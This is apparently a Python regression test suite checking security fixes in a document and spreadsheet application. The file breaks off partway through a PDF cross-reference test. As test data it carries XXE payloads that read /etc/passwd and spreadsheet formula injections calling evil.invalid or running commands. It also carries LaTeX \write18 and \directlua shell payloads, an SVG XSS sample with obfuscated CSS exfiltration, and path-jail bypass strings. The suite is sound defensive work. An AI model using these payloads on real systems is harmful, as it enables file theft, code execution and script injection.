"""
Red-Team Round 2 — Python Security, Hardening & Anti-DoS Regression Suite
=========================================================================
Covers all 12 confirmed Python RT2 breaks permanently fixed across 22 modules:
  #1  Multi-encoding XXE (UTF-8/16-LE/16-BE/32-LE/32-BE) & Duplicate ZIP Entries
  #2  XLSX / ODS / CSV Formula Injection Bypasses (namespaced funcs, URIs, leading ctrl/BOM)
  #4  LaTeX & BibTeX Command Injection (\\write18, \\input, metadata/citekey breakout)
  #6  Systemic Python ReDoS / O(N^2) DoS across 8 modules
  #7  AI Project-Jail Policy Bypass (any dot-prefixed segment, trailing dot/space NTFS bypass)
  #8  SVG <style> / CSS escape+comment / SMIL / <ev:listener> XSS across 3 SVG pipelines
  #10 PDF Toolkit MediaBox / FontSize Overflow & non-finite operator guard
  #11 PDF Toolkit pypdf Security-Fallback Bypass & Negative / OOB XRef Offset
  #12 Numerical DoS / NaN / Underflow in math_prog.py & stat_engine.py
  #13 vector_scale_presets.py viewBox="0 0 inf" / >1e9 overflow
  #14 ai/skills.py Non-UTF-8 File structured ValueError
  #15 sql_studio.py Surrogate / NUL structured error dict
"""

from __future__ import annotations

import ast
import csv
import io
import math
import os
import pathlib
import tempfile
import time
import unittest
import warnings
import xml.etree.ElementTree as ET
import zipfile
from unittest import mock

from multi_writer.ai.skills import (
    ManuscriptEditAction,
    ManuscriptInteraction,
    _resolve_jailed_project_file,
)
from multi_writer.analysis.grammar import OfflineGrammarChecker
from multi_writer.analysis.nlp_context import LocalEntityTracker
from multi_writer.analysis.readability_linter import ReadabilityStyleLinter
from multi_writer.core.knowledge_graph import _mask_code_regions, parse_wikilinks
from multi_writer.core.security import SecurityError
from multi_writer.core.universal_import import (
    UniversalImportError,
    _parse_xml_bytes_safe,
    _read_hardened_zip,
)
from multi_writer.core.vault_privacy import PrivacyPreflightScanner
from multi_writer.data_studio.calc_workbook import CalcWorkbook
from multi_writer.data_studio.dataset import TabularDataset
from multi_writer.data_studio.math_prog import MatrixEngine, OptimizeEngine
from multi_writer.data_studio.sql_studio import OfflineSqlEngine
from multi_writer.data_studio.stat_engine import StatisticaEngine
from multi_writer.data_studio.svg_annotator import SvgAnnotationCanvas
from multi_writer.data_studio.table_exporter import TableExporter
from multi_writer.data_studio.vector_scale_presets import scale_svg_for_medium
from multi_writer.data_studio.xlsx_export import XlsxExporter, _is_dangerous_formula
from multi_writer.export.docx_export import DocxEngine, _assert_no_xml_xxe as docx_assert_xxe
from multi_writer.export.exporter import ManuscriptExporter
from multi_writer.export.odt_export import (
    OdtExporter,
    _fit_odt_image_cm,
    _sanitize_odt_svg_bytes,
)
from multi_writer.references import pdf_toolkit as tk
from multi_writer.references.manager import (
    ReferenceItem,
    ReferenceManager,
    _strip_non_citation_regions,
)
from multiwriter.docx_engine.omml_converter import latex_to_omml_xml
from multiwriter.docx_engine.svg_vector import _sanitize_svg_xml_bytes
from multiwriter.parser.bib_resolver import parse_bib_text
from multiwriter.parser.latex_ast import clean_plain_text


_REPO_ROOT = pathlib.Path(__file__).resolve().parent.parent

_XXE_DOC_XML = (
    '<?xml version="1.0"?>'
    '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
    '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
    '<w:body><w:p><w:r><w:t>&xxe;</w:t></w:r></w:p></w:body></w:document>'
)

_XXE_SVG_XML = (
    '<?xml version="1.0"?>'
    '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100"><text>&xxe;</text></svg>'
)

_CLEAN_DOC_XML = (
    b'<?xml version="1.0" encoding="UTF-8"?>'
    b'<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
    b'<w:body><w:p><w:r><w:t>Hello World</w:t></w:r></w:p></w:body></w:document>'
)

_CLEAN_ODT_CONTENT = (
    b'<?xml version="1.0" encoding="UTF-8"?>'
    b'<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
    b'xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0">'
    b'<office:body><office:text><text:p>Hello ODT</text:p></office:text></office:body>'
    b'</office:document-content>'
)


def _encode_xml_variants(xml_text: str):
    """Yield (label, encoded_bytes) covering UTF-8, UTF-16-LE/BE (BOM & BOM-less), UTF-32-LE/BE."""
    return [
        ("utf-8", xml_text.encode("utf-8")),
        ("utf-16-le-bom", b"\xff\xfe" + xml_text.encode("utf-16-le")),
        ("utf-16-le-nobom", xml_text.encode("utf-16-le")),
        ("utf-16-be-bom", b"\xfe\xff" + xml_text.encode("utf-16-be")),
        ("utf-16-be-nobom", xml_text.encode("utf-16-be")),
        ("utf-32-le-bom", b"\xff\xfe\x00\x00" + xml_text.encode("utf-32-le")),
        ("utf-32-le-nobom", xml_text.encode("utf-32-le")),
        ("utf-32-be-bom", b"\x00\x00\xfe\xff" + xml_text.encode("utf-32-be")),
        ("utf-32-be-nobom", xml_text.encode("utf-32-be")),
    ]


def _build_minimal_pdf(media_box_bytes: bytes = b"[0 0 612 792]", xref_override: bytes | None = None) -> bytes:
    """Build a minimal valid (or deliberately malformed) single-page PDF 1.4 byte stream."""
    objs = [
        (1, b"<< /Type /Catalog /Pages 2 0 R >>"),
        (2, b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>"),
        (3, b"<< /Type /Page /Parent 2 0 R /MediaBox " + media_box_bytes + b" /Contents 4 0 R >>"),
        (4, b"<< /Length 2 >>\nstream\nq\nendstream"),
    ]
    out = bytearray(b"%PDF-1.4\n")
    offsets = {}
    for oid, body in objs:
        offsets[oid] = len(out)
        out.extend(f"{oid} 0 obj\n".encode("ascii"))
        out.extend(body)
        out.extend(b"\nendobj\n")
    xref_pos = len(out)
    if xref_override is not None:
        out.extend(xref_override)
    else:
        out.extend(b"xref\n0 5\n0000000000 65535 f \n")
        for oid in (1, 2, 3, 4):
            out.extend(f"{offsets[oid]:010d} 00000 n \n".encode("ascii"))
    out.extend(b"trailer\n<< /Size 5 /Root 1 0 R >>\nstartxref\n")
    out.extend(f"{xref_pos}\n%%EOF\n".encode("ascii"))
    return bytes(out)


class TestRT2Break01MultiEncodingXxeAndDuplicateZip(unittest.TestCase):
    """Break #1: Multi-encoding XXE (UTF-16/32 BOM & BOM-less) & Duplicate ZIP member blocking."""

    def test_01a_docx_multi_encoding_xxe_blocked_across_xml_and_rels(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            for enc_name, payload in _encode_xml_variants(_XXE_DOC_XML):
                docx_assert_xxe_failed = False
                try:
                    docx_assert_xxe(payload, f"test_{enc_name}.xml")
                except ValueError:
                    docx_assert_xxe_failed = True
                self.assertTrue(docx_assert_xxe_failed, f"docx _assert_no_xml_xxe missed {enc_name}")

                # Embed inside word/styles.xml and word/_rels/document.xml.rels (not only word/document.xml)
                for member in ("word/document.xml", "word/styles.xml", "word/_rels/document.xml.rels"):
                    path = os.path.join(tmp, f"xxe_{enc_name}_{member.replace('/', '_')}.docx")
                    with zipfile.ZipFile(path, "w") as zf:
                        zf.writestr("word/document.xml", payload if member == "word/document.xml" else _CLEAN_DOC_XML)
                        if member != "word/document.xml":
                            zf.writestr(member, payload)
                    with self.assertRaises(ValueError, msg=f"DocxEngine.import_docx missed {enc_name} in {member}"):
                        DocxEngine.import_docx(path)
                    with self.assertRaises(ValueError, msg=f"extract_docx_comments missed {enc_name} in {member}"):
                        DocxEngine.extract_docx_comments_and_revisions(path)

    def test_01b_odt_multi_encoding_xxe_blocked_across_all_xml_and_fit_image(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            for enc_name, payload in _encode_xml_variants(_XXE_DOC_XML):
                for member in ("content.xml", "meta.xml", "styles.xml", "settings.xml"):
                    path = os.path.join(tmp, f"xxe_{enc_name}_{member}.odt")
                    with zipfile.ZipFile(path, "w") as zf:
                        zf.writestr("content.xml", payload if member == "content.xml" else _CLEAN_ODT_CONTENT)
                        if member != "content.xml":
                            zf.writestr(member, payload)
                    with self.assertRaises(ValueError, msg=f"OdtExporter.import_odt missed {enc_name} in {member}"):
                        OdtExporter.import_odt(path)

            # _fit_odt_image_cm must reject multi-encoding XXE SVG fail-closed
            for enc_name, svg_payload in _encode_xml_variants(_XXE_SVG_XML):
                svg_path = os.path.join(tmp, f"xxe_{enc_name}.svg")
                with open(svg_path, "wb") as fh:
                    fh.write(svg_payload)
                with self.assertRaises(ValueError, msg=f"_fit_odt_image_cm missed {enc_name}"):
                    _fit_odt_image_cm(svg_path)

    def test_01c_universal_import_multi_encoding_xxe_blocked(self) -> None:
        for enc_name, payload in _encode_xml_variants(_XXE_DOC_XML):
            with self.assertRaises(UniversalImportError, msg=f"_parse_xml_bytes_safe missed {enc_name}") as ctx:
                _parse_xml_bytes_safe(payload, f"test_{enc_name}.xml")
            self.assertEqual(ctx.exception.error_code, "MW-E008")

    def test_01d_svg_annotator_multi_encoding_xxe_blocked(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            for enc_name, svg_payload in _encode_xml_variants(_XXE_SVG_XML):
                svg_path = os.path.join(tmp, f"annot_xxe_{enc_name}.svg")
                with open(svg_path, "wb") as fh:
                    fh.write(svg_payload)
                canvas = SvgAnnotationCanvas()
                with self.assertRaises(ValueError, msg=f"load_base_svg(path) missed {enc_name}"):
                    canvas.load_base_svg(svg_path, is_path=True)
                with self.assertRaises(ValueError, msg=f"load_base_svg(bytes) missed {enc_name}"):
                    canvas.load_base_svg(svg_payload)

    def test_01e_duplicate_zip_entries_rejected_fail_closed(self) -> None:
        with tempfile.TemporaryDirectory() as tmp, warnings.catch_warnings():
            warnings.simplefilter("ignore", UserWarning)
            # Duplicate word/document.xml in DOCX
            dup_docx = os.path.join(tmp, "dup.docx")
            with zipfile.ZipFile(dup_docx, "w") as zf:
                zf.writestr("word/document.xml", _CLEAN_DOC_XML)
                zf.writestr("word/document.xml", _CLEAN_DOC_XML)
            with self.assertRaises(ValueError):
                DocxEngine.import_docx(dup_docx)
            with self.assertRaises(ValueError):
                DocxEngine.extract_docx_comments_and_revisions(dup_docx)
            with self.assertRaises(UniversalImportError):
                _read_hardened_zip(dup_docx)

            # Alias duplicate ./word/document.xml + word/document.xml
            alias_docx = os.path.join(tmp, "alias.docx")
            with zipfile.ZipFile(alias_docx, "w") as zf:
                zf.writestr("word/document.xml", _CLEAN_DOC_XML)
                zf.writestr("./word/document.xml", _CLEAN_DOC_XML)
            with self.assertRaises(ValueError):
                DocxEngine.import_docx(alias_docx)
            with self.assertRaises(UniversalImportError):
                _read_hardened_zip(alias_docx)

            # Duplicate content.xml in ODT
            dup_odt = os.path.join(tmp, "dup.odt")
            with zipfile.ZipFile(dup_odt, "w") as zf:
                zf.writestr("content.xml", _CLEAN_ODT_CONTENT)
                zf.writestr("content.xml", _CLEAN_ODT_CONTENT)
            with self.assertRaises(ValueError):
                OdtExporter.import_odt(dup_odt)


class TestRT2Break02FormulaInjection(unittest.TestCase):
    """Break #2: XLSX / ODS / CSV formula injection bypasses."""

    def test_02a_xlsx_namespaced_functions_and_external_uris_blocked(self) -> None:
        hostile_formulas = [
            '=com.microsoft.WEBSERVICE("http://evil.invalid/leak")',
            '=_xlfn._xlws.WEBSERVICE("https://evil.invalid")',
            '=ORG.OPENOFFICE.HYPERLINK("https://evil.invalid","click")',
            '=custom.ns.IMPORTXML("https://evil.invalid","//a")',
            '=ns.a.b.IMPORTDATA("https://evil.invalid/d.csv")',
            '=ns.IMPORTFEED("https://evil.invalid/f")',
            '=ns.IMPORTHTML("https://evil.invalid","table",1)',
            '=ns.IMPORTRANGE("id","A1:B2")',
            '=ns.RTD("prog","","topic")',
            '=ns.CALL("kernel32","WinExec","JC","calc",1)',
            '=ns.REGISTER("kernel32","WinExec")',
            '=ns.REGISTER.ID("kernel32","WinExec")',
            '=ns.DDE("cmd","/c calc","a")',
            '=ns.CMD("/c calc")',
            '=ns.SHELL("id")',
            '=ns.EXEC("id")',
            '=ns.INFO("directory")',
            '=ns.SQL.REQUEST("DSN=x")',
            '=ns.FILTERXML(A1,"//x")',
            '=EUROCONVERT(1,"DEM","EUR")',
            '=ns.EUROCONVERT(1,"DEM","EUR")',
            "='file:///etc/passwd'#$Sheet1.A1",
            "='https://evil.invalid/a.xlsx'#$Sheet1.A1",
            "='ftp://evil.invalid/a.xlsx'#$Sheet1.A1",
        ]
        for f in hostile_formulas:
            self.assertTrue(_is_dangerous_formula(f), f"xlsx _is_dangerous_formula missed: {f}")

        # Safe formulas remain allowed
        self.assertFalse(_is_dangerous_formula("=SUM(A1:A10)"))
        self.assertFalse(_is_dangerous_formula("=AVERAGE(Sheet1!A1:A5)", allowed_sheet_names={"sheet1"}))

        # End-to-end XLSX workbook export downgrades hostile formulas (zero <f> tags for them)
        wb = CalcWorkbook()
        sh = wb.get_sheet()
        sh.set_cell(0, 0, None, formula='=com.microsoft.WEBSERVICE("http://evil.invalid")')
        sh.set_cell(1, 0, None, formula='=EUROCONVERT(1,"DEM","EUR")')
        sh.set_cell(2, 0, None, formula="='file:///etc/passwd'#$Sheet1.A1")
        sh.set_cell(3, 0, None, formula="=SUM(B1:B2)")
        with tempfile.TemporaryDirectory() as tmp:
            out_xlsx = os.path.join(tmp, "out.xlsx")
            XlsxExporter.export_workbook_to_xlsx(wb, out_xlsx)
            with zipfile.ZipFile(out_xlsx, "r") as zf:
                sheet_xml = zf.read("xl/worksheets/sheet1.xml").decode("utf-8")
            self.assertNotIn("<f>com.microsoft.WEBSERVICE", sheet_xml)
            self.assertNotIn("<f>EUROCONVERT", sheet_xml)
            self.assertNotIn("<f>'file://", sheet_xml)
            self.assertIn("<f>SUM(B1:B2)</f>", sheet_xml)

    def test_02b_calc_workbook_ods_blocks_namespaced_uris_and_dangerous_funcs(self) -> None:
        wb = CalcWorkbook()
        sh = wb.get_sheet()
        hostile = [
            '=COM.MICROSOFT.WEBSERVICE("https://evil.invalid")',
            "='file:///etc/passwd'#$Sheet1.A1",
            "='http://evil.invalid/x.ods'#$Sheet1.A1",
            "='https://evil.invalid/x.ods'#$Sheet1.A1",
            "='ftp://evil.invalid/x.ods'#$Sheet1.A1",
            '=INFO("directory")',
            '=REGISTER("kernel32","WinExec")',
            '=SQL.REQUEST("DSN=prod")',
            '=EUROCONVERT(1,"DEM","EUR")',
        ]
        for r, f in enumerate(hostile):
            sh.set_cell(r, 0, None, formula=f)
        sh.set_cell(len(hostile), 0, None, formula="=SUM(B1:B5)")

        with tempfile.TemporaryDirectory() as tmp:
            out_ods = os.path.join(tmp, "out.ods")
            wb.export_ods(out_ods)
            with zipfile.ZipFile(out_ods, "r") as zf:
                content = zf.read("content.xml").decode("utf-8")
            root = ET.fromstring(content.encode("utf-8"))
            table_ns = "urn:oasis:names:tc:opendocument:xmlns:table:1.0"
            formulas = [
                el.get(f"{{{table_ns}}}formula")
                for el in root.iter(f"{{{table_ns}}}table-cell")
                if el.get(f"{{{table_ns}}}formula")
            ]
            self.assertEqual(len(formulas), 1, f"Unexpected active ODS formulas: {formulas}")
            self.assertIn("SUM(B1:B5)", formulas[0])

    def test_02c_calc_workbook_export_csv_and_tsv_sanitize_formulas_by_default(self) -> None:
        wb = CalcWorkbook()
        sh = wb.get_sheet()
        sh.set_cell(0, 0, "=CMD|'/C calc'!A0")
        sh.set_cell(0, 1, " +CMD|'/C calc'!A0")
        sh.set_cell(0, 2, "-3.14")
        sh.set_cell(0, 3, "+1.5")
        sh.set_cell(0, 4, "NormalText")

        with tempfile.TemporaryDirectory() as tmp:
            csv_path = os.path.join(tmp, "out.csv")
            wb.export_csv(csv_path)
            with open(csv_path, "r", encoding="utf-8", newline="") as fh:
                row = next(csv.reader(fh))
            self.assertTrue(row[0].startswith("'"), f"Row 0 not neutralized: {row[0]!r}")
            self.assertTrue(row[1].startswith("'"), f"Row 1 not neutralized: {row[1]!r}")
            self.assertEqual(row[2], "-3.14")
            self.assertEqual(row[3], "+1.5")
            self.assertEqual(row[4], "NormalText")

            tsv_path = os.path.join(tmp, "out.tsv")
            wb.export_tsv(tsv_path)
            with open(tsv_path, "r", encoding="utf-8", newline="") as fh:
                trow = next(csv.reader(fh, delimiter="\t"))
            self.assertTrue(trow[0].startswith("'"))
            self.assertEqual(trow[2], "-3.14")
            self.assertEqual(trow[3], "+1.5")

    def test_02d_table_exporter_neutralize_csv_cell_leading_ctrl_ws_bom(self) -> None:
        hostile = [
            " +CMD|'/C calc'!A0",
            " -CMD|'/C calc'!A0",
            " \t=CMD|'/C calc'!A0",
            "\n=CMD|'/C calc'!A0",
            "\x00=CMD|'/C calc'!A0",
            "\ufeff=CMD|'/C calc'!A0",
            "\r\n+1+1",
            "\x0b@SUM(1,2)",
        ]
        for cell in hostile:
            out = TableExporter._neutralize_csv_cell(cell)
            self.assertTrue(out.startswith("'"), f"Failed to neutralize {cell!r} -> {out!r}")

        # Pure finite signed numbers remain untouched
        for safe_num in ("-3.14", "+1.5", "-0.001", "+2.5e-4", "Plain text"):
            self.assertEqual(TableExporter._neutralize_csv_cell(safe_num), safe_num)


class TestRT2Break04LatexBibtexInjection(unittest.TestCase):
    """Break #4: LaTeX & BibTeX command injection neutralization."""

    def test_04a_export_latex_neutralizes_primitives_and_escapes_metadata(self) -> None:
        evil_title = r"My Paper}\immediate\write18{id}\title{Pwn"
        evil_author = r"Alice}\directlua{os.execute('id')}\author{Bob"
        md = "\n".join([
            r"# Heading \input{/etc/passwd} \ShellEscape{id}",
            r"Body with \immediate\write18{id} and \openout\f=pwn.txt and \openin\g=/etc/passwd.",
            r"More primitives: \include{evil} \catcode`\@=11 \special{ps:evil} \readline0 to \x \csname write\endcsname.",
            r"Link: [click](https://example.com}\immediate\write18{id}{)",
            r"![Cap \write18{id}](fig.png)",
            r"Math: $\directlua{os.execute('id')} + x^2$",
            "",
            r"| Col \input{/etc/passwd} | Value |",
            "| --- | --- |",
            r"| \immediate\write18{id} | 42 |",
        ])
        tex = ManuscriptExporter.export_latex(md, None, title=evil_title, author=evil_author)
        forbidden_active = (
            r"\write18",
            r"\immediate",
            r"\openin",
            r"\openout",
            r"\input{",
            r"\include{",
            r"\directlua",
            r"\catcode",
            r"\special",
            r"\readline",
            r"\ShellEscape",
            r"\csname",
        )
        for tok in forbidden_active:
            self.assertNotIn(tok, tex, f"Active dangerous TeX primitive {tok!r} leaked into exported .tex")
        # Metadata must not break out of \title{...} or \author{...}
        self.assertIn(r"\title{My Paper\}\textbackslash{}immediate", tex)
        self.assertIn(r"\author{Alice\}\textbackslash{}directlua", tex)
        # Benign constructs still present (and \href breakout percent-escaped safely for TeX)
        self.assertIn(r"\includegraphics", tex)
        self.assertIn(r"\begin{tabular}", tex)
        self.assertIn(r"\href{https://example.com\%7D", tex)

    def test_04b_bibtex_sanitizes_citekey_and_neutralizes_dangerous_tex(self) -> None:
        mgr = ReferenceManager()
        evil_item = ReferenceItem(
            citekey='smith2024}, @preamble{"\\immediate\\write18{id}"} x',
            entry_type="article",
            title=r"Study \immediate\write18{id} and \input{/etc/passwd}",
            authors=[r"Doe, \directlua{os.execute('id')} Jane"],
            year="2024",
            journal=r"J. \openout\f=x Science",
            abstract=r"Contains \catcode and \ShellEscape{cmd} and \csname x\endcsname.",
        )
        mgr.add(evil_item)
        with tempfile.TemporaryDirectory() as tmp:
            bib_path = os.path.join(tmp, "refs.bib")
            mgr.export_bibtex(bib_path)
            bib_text = pathlib.Path(bib_path).read_text(encoding="utf-8")

        header_line = bib_text.splitlines()[0]
        self.assertTrue(header_line.startswith("@article{") and header_line.endswith(","))
        emitted_key = header_line[len("@article{"):-1]
        self.assertRegex(emitted_key, r"^[A-Za-z0-9_.:-]+$")
        for bad in (r"\write18", r"\immediate", r"\input", r"\openout", r"\directlua", r"\catcode", r"\ShellEscape", r"\csname"):
            self.assertNotIn(bad, bib_text, f"Active TeX primitive {bad!r} leaked into BibTeX output")


class TestRT2Break06RedosDos(unittest.TestCase):
    """Break #6: Systemic Python ReDoS / O(N^2) DoS eliminated across all 8 modules."""

    def _assert_fast(self, label: str, fn, budget_sec: float) -> None:
        t0 = time.perf_counter()
        fn()
        dt = time.perf_counter() - t0
        self.assertLess(dt, budget_sec, f"{label} took {dt:.3f}s (budget {budget_sec:.2f}s)")

    def test_06_all_eight_modules_linear_under_hostile_inputs(self) -> None:
        scanner = PrivacyPreflightScanner()
        grammar = OfflineGrammarChecker()
        linter = ReadabilityStyleLinter()
        ner = LocalEntityTracker()

        self._assert_fast("vault_privacy 'the '*30000", lambda: scanner.scan_text("the " * 30000), 0.35)
        self._assert_fast("grammar '$'*50000", lambda: grammar.check("$" * 50000), 0.35)
        self._assert_fast("grammar '`'*50000", lambda: grammar.check("`" * 50000), 0.35)
        self._assert_fast("grammar '\\begin{align}'*3000", lambda: grammar.check(r"\begin{align}" * 3000), 0.35)
        self._assert_fast("readability 'a'*100000", lambda: linter.analyze_text("a" * 100000), 0.50)
        self._assert_fast("readability '['*100000", lambda: linter.analyze_text("[" * 100000), 0.50)
        self._assert_fast("readability '[['*20000", lambda: linter.analyze_text("[[" * 20000), 0.50)
        self._assert_fast("readability '\\begin{align}'*3000", lambda: linter.analyze_text(r"\begin{align}" * 3000), 0.50)
        self._assert_fast("nlp_context '['*100000", lambda: ner._fallback_ner("[" * 100000), 0.25)
        self._assert_fast("nlp_context '[['*20000", lambda: ner._fallback_ner("[[" * 20000), 0.25)
        self._assert_fast("manager '`'*50000", lambda: _strip_non_citation_regions("`" * 50000), 0.25)
        self._assert_fast("manager '``a'*20000", lambda: _strip_non_citation_regions("``a" * 20000), 0.25)
        self._assert_fast("knowledge_graph '`'*50000", lambda: _mask_code_regions("`" * 50000), 0.25)
        self._assert_fast("knowledge_graph parse_wikilinks '`'*50000", lambda: parse_wikilinks("`" * 50000), 0.25)
        self._assert_fast("bib_resolver clean_plain_text '{++'*50000", lambda: clean_plain_text("{++" * 50000), 0.50)
        self._assert_fast("bib_resolver parse_bib_text '@article{'*30000", lambda: parse_bib_text("@article{" * 30000), 0.40)
        self._assert_fast("omml '['*100000", lambda: latex_to_omml_xml("[" * 100000), 0.25)
        self._assert_fast("omml '{++'*50000", lambda: latex_to_omml_xml("{++" * 50000), 0.25)
        self._assert_fast("omml '$'*50000", lambda: latex_to_omml_xml("$" * 50000), 0.25)
        self._assert_fast("omml display '{++'*50000", lambda: latex_to_omml_xml("{++" * 50000, display=True), 0.25)


class TestRT2Break07AiProjectJail(unittest.TestCase):
    """Break #7: AI project-jail blocks ANY dot-prefixed segment and trailing dot/space NTFS tricks."""

    def test_07_dot_segments_and_trailing_dots_or_spaces_rejected(self) -> None:
        with tempfile.TemporaryDirectory() as root:
            blocked_paths = [
                ".github/workflows/ci.yml",
                ".vscode/tasks.json",
                ".env/secrets.json",
                "chapters/.hidden/note.md",
                ".git./config.txt",
                ".git /hooks.txt",
                "sub/.git./file.md",
                "chapters/intro.md.",
                "chapters/intro.md ",
                "chapters./intro.md",
                "chapters /intro.md",
            ]
            for rel in blocked_paths:
                with self.assertRaises(SecurityError, msg=f"Project jail failed to block {rel!r}"):
                    _resolve_jailed_project_file(root, rel)

            # Valid nested prose file still passes
            target, norm = _resolve_jailed_project_file(root, "chapters/intro.md")
            self.assertEqual(norm, "chapters/intro.md")
            self.assertTrue(target.endswith(os.path.join("chapters", "intro.md")))


class TestRT2Break08SvgXss(unittest.TestCase):
    """Break #8: Unified SVG XSS sanitization across vector_scale_presets, odt_export, svg_vector."""

    HOSTILE_SVG = (
        '<svg xmlns="http://www.w3.org/2000/svg" '
        'xmlns:xlink="http://www.w3.org/1999/xlink" '
        'xmlns:ev="http://www.w3.org/2001/xml-events" '
        'xmlns:svg="http://www.w3.org/2000/svg" '
        'viewBox="0 0 200 100" onload="alert(1)">'
        '<defs><linearGradient id="grad1"/></defs>'
        '<style>'
        '/* comment */ @import url("https://evil.invalid/a.css"); '
        '@\\69mport "https://evil.invalid/b.css"; '
        'rect.bad { fill: \\75\\72\\6c(https://evil.invalid/leak); '
        'background: u/*x*/rl("javascript:alert(1)"); '
        'width: expr/*x*/ession(alert(1)); '
        'behavior: url(xss.htc); -moz-binding: url(xss.xml); } '
        '.good { font-size: 10pt; fill: url(#grad1); }'
        '</style>'
        '<svg:script>alert(1)</svg:script>'
        '<foreignObject><body xmlns="http://www.w3.org/1999/xhtml"><script>alert(2)</script></body></foreignObject>'
        '<iframe src="https://evil.invalid"/>'
        '<object data="https://evil.invalid"/>'
        '<embed src="https://evil.invalid"/>'
        '<applet code="Evil.class"/>'
        '<handler>alert(3)</handler>'
        '<ev:listener event="load" handler="#x"/>'
        '<set attributeName="onbegin" to="alert(4)"/>'
        '<animate attributeName="href" values="javascript:alert(5)"/>'
        '<animateColor attributeName="fill" values="red"/>'
        '<animateTransform attributeName="transform" type="rotate"/>'
        '<animateMotion path="M0,0 L10,10"/>'
        '<discard begin="0s"/>'
        '<rect x="5" y="5" width="50" height="50" onclick="alert(6)" '
        'style="fill: \\75rl(\'https://evil.invalid/x\'); background: data:text/html,evil; '
        'stroke: data:image/svg+xml,evil; color: vbscript:msgbox(1); stroke-width: 1.5px"/>'
        '<a xlink:href="java\tscript:alert(7)"><text x="10" y="20">SafeText</text></a>'
        '</svg>'
    )

    def _assert_svg_sanitized(self, label: str, out_xml: str) -> None:
        self.assertTrue(out_xml, f"{label} returned empty SVG")
        root = ET.fromstring(out_xml.encode("utf-8"))
        forbidden_tags = {
            "script", "foreignobject", "iframe", "object", "embed", "applet",
            "handler", "listener", "set", "animate", "animatecolor",
            "animatetransform", "animatemotion", "discard",
        }
        for el in root.iter():
            ltag = el.tag.rsplit("}", 1)[-1].rsplit(":", 1)[-1].lower()
            self.assertNotIn(ltag, forbidden_tags, f"{label} leaked forbidden tag <{ltag}>")
            for ak, av in el.attrib.items():
                la = ak.rsplit("}", 1)[-1].rsplit(":", 1)[-1].lower()
                self.assertFalse(la.startswith("on"), f"{label} leaked event attr {ak}")
                if la in ("href", "src"):
                    self.assertNotIn("javascript", av.lower(), f"{label} leaked javascript href")
        low = out_xml.lower()
        for bad_css in ("@import", "evil.invalid", "javascript:", "vbscript:", "expression(", "behavior:", "-moz-binding", "data:text/html", "data:image/svg+xml"):
            self.assertNotIn(bad_css, low, f"{label} leaked dangerous CSS/payload token {bad_css!r}")
        # Benign CSS rule and inline safe declaration preserved
        self.assertIn("font-size: 10pt", low, f"{label} dropped benign <style> rule")
        self.assertIn("stroke-width: 1.5px", low, f"{label} dropped benign inline style")

    def test_08_unified_svg_xss_sanitization_all_three_modules(self) -> None:
        scaled = scale_svg_for_medium(self.HOSTILE_SVG, "a4_thesis")
        self._assert_svg_sanitized("vector_scale_presets", scaled)

        odt_clean = _sanitize_odt_svg_bytes(self.HOSTILE_SVG.encode("utf-8"))
        self.assertIsNotNone(odt_clean)
        self._assert_svg_sanitized("odt_export", odt_clean.decode("utf-8"))

        vec_clean = _sanitize_svg_xml_bytes(self.HOSTILE_SVG.encode("utf-8"))
        self.assertIsNotNone(vec_clean)
        self._assert_svg_sanitized("svg_vector", vec_clean.decode("utf-8"))


class TestRT2Break10PdfMediaBoxAndFontSize(unittest.TestCase):
    """Break #10: pdf_toolkit MediaBox bounds & stamp_pdf font-size cap."""

    def test_10a_mediabox_overflow_and_degenerate_boxes_rejected(self) -> None:
        bad_boxes = [
            b"[0 0 1e9 1e9]",
            b"[0 0 1e308 1e308]",
            b"[-2000000 0 100 100]",
            b"[100 100 50 50]",
            b"[0 0 0 100]",
            b"[0 0 100]",
        ]
        for mb in bad_boxes:
            pdf = _build_minimal_pdf(media_box_bytes=mb)
            with self.assertRaises(tk.PdfValidationError, msg=f"stamp_pdf accepted bad MediaBox {mb!r}"):
                tk.stamp_pdf(pdf, watermark="DRAFT")

    def test_10b_stamp_font_sizes_capped_at_1000pt(self) -> None:
        pdf = _build_minimal_pdf()
        with self.assertRaises(tk.PdfValidationError):
            tk.stamp_pdf(pdf, watermark="DRAFT", watermark_font_size=1000.1)
        with self.assertRaises(tk.PdfValidationError):
            tk.stamp_pdf(pdf, watermark="DRAFT", watermark_font_size=1e308)
        with self.assertRaises(tk.PdfValidationError):
            tk.stamp_pdf(pdf, header="H", header_font_size=1001.0)
        with self.assertRaises(tk.PdfValidationError):
            tk.stamp_pdf(pdf, footer="F", footer_font_size=5000.0)
        # Valid <= 1000.0 succeeds cleanly
        out = tk.stamp_pdf(pdf, watermark="DRAFT", watermark_font_size=48.0, header="H", footer="F")
        self.assertTrue(out.startswith(b"%PDF-"))


class TestRT2Break11PdfSecurityFallbackAndNegXref(unittest.TestCase):
    """Break #11: pypdf security-fallback bypass blocked & negative/OOB xref offsets rejected."""

    def test_11a_negative_and_oob_classic_xref_offsets_rejected_without_pypdf_fallback(self) -> None:
        neg_xref = (
            b"xref\n0 5\n"
            b"0000000000 65535 f \n"
            b"-000000180 00000 n \n"
            b"0000000050 00000 n \n"
            b"0000000100 00000 n \n"
            b"0000000150 00000 n \n"
        )
        pdf_neg = _build_minimal_pdf(xref_override=neg_xref)

        fake_pypdf = mock.MagicMock()
        fake_pypdf.PdfReader.side_effect = AssertionError("pypdf.PdfReader fallback MUST NOT run on security PdfValidationError!")

        with mock.patch.object(tk, "PYPDF_AVAILABLE", True), mock.patch.object(tk, "_pypdf_mod", fake_pypdf):
            with self.assertRaises(tk.PdfValidationError):
                tk._parse_pdf_document(pdf_neg, label="neg_xref")
            fake_pypdf.PdfReader.assert_not_called()

        # Out-of-bounds positive offset also rejected without pypdf fallback
        oob_xref = (
            b"xref\n0 5\n"
            b"0000000000 65535 f \n"
            b"9999999999 00000 n \n"
            b"0000000050 00000 n \n"
            b"0000000100 00000 n \n"
